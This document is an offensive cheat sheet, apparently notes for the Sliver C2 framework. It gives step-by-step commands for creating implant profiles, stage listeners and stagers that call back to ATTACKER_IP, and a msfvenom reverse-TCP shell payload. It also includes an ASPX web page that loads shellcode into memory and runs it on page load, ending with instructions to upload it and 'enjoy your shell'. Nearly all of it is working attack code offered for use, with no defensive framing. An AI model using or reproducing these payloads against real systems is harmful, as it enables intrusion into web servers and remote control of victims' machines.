# Stagers

### 1) Create a profile

Profile is an implant blueprint defining a configuration to be reused

```
sliver > profiles new --http ATTACKER_IP:PORT --format shellcode PROFILE_NAME
```

### 2) Create a stage listener

```
sliver > stage-listener --url tcp://ATTACKER_IP:STAGER_PORT --profile PROFILE_NAME
```

### 3) Create a listener

```
sliver > http -L ATTACKER_IP -l PORT
```

### 4) Create Stager

```
sliver > generate stager --lhost ATTACKER_IP --lport STAGER_PORT --format csharp --save staged.txt
```

### 5) Generate payload

Our example is csharp

```
msfvenom -p windows/shell/reverse_tcp LHOST=ATTACKER_IP LPORT=STAGER_PORT -f aspx > sliver.aspx
```

### 6) take the generated payload in staged.txt and change the payload in the Page_Load function. The byte[] array will be defined with a different name; it is pretty important to put the new byte[511] array from staged.txt into the byte[] mO0UY declaration in the example below in the sliver.aspx file

```
<%@ Page Language="C#" AutoEventWireup="true" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
    private static Int32 MEM_COMMIT=0x1000;
    private static IntPtr PAGE_EXECUTE_READWRITE=(IntPtr)0x40;

    [System.Runtime.InteropServices.DllImport("kernel32")]
    private static extern IntPtr VirtualAlloc(IntPtr lpStartAddr,UIntPtr size,Int32 flAllocationType,IntPtr flProtect);

    [System.Runtime.InteropServices.DllImport("kernel32")]
    private static extern IntPtr CreateThread(IntPtr lpThreadAttributes,UIntPtr dwStackSize,IntPtr lpStartAddress,IntPtr 
param,Int32 dwCreationFlags,ref IntPtr lpThreadId);

    protected void Page_Load(object sender, EventArgs e)
    {
        byte[] mO0UY = new byte[511] {0xfc,0x48,0x83,0xe4,0xf0,0xe8,
        0xcc,0x00,0x00,0x00,0x41,0x51,0x41,0x50,0x52,0x48,0x31,0xd2,
        0x51,0x65,0x48,0x8b,0x52,0x60,0x48,0x8b,0x52,0x18,0x48,0x8b,
        0x52,0x20,0x56,0x48,0x0f,0xb7,0x4a,0x4a,0x48,0x8b,0x72,0x50,
        0x4d,0x31,0xc9,0x48,0x31,0xc0,0xac,0x3c,0x61,0x7c,0x02,0x2c,
        0x20,0x41,0xc1,0xc9,0x0d,0x41,0x01,0xc1,0xe2,0xed,0x52,0x48,
        0x8b,0x52,0x20,0x8b,0x42,0x3c,0x48,0x01,0xd0,0x41,0x51,0x66,
        0x81,0x78,0x18,0x0b,0x02,0x0f,0x85,0x72,0x00,0x00,0x00,0x8b,
        0x80,0x88,0x00,0x00,0x00,0x48,0x85,0xc0,0x74,0x67,0x48,0x01
<SNIP>
IntPtr dY02WwpjPaDe = IntPtr.Zero;
        IntPtr et3XGeh06U = CreateThread(IntPtr.Zero,UIntPtr.Zero,fCLx5,IntPtr.Zero,0,ref dY02WwpjPaDe);
    }
</script>
```

### 7) Upload payload and enjoy your shell!

```
sliver > use SESSION_ID
```
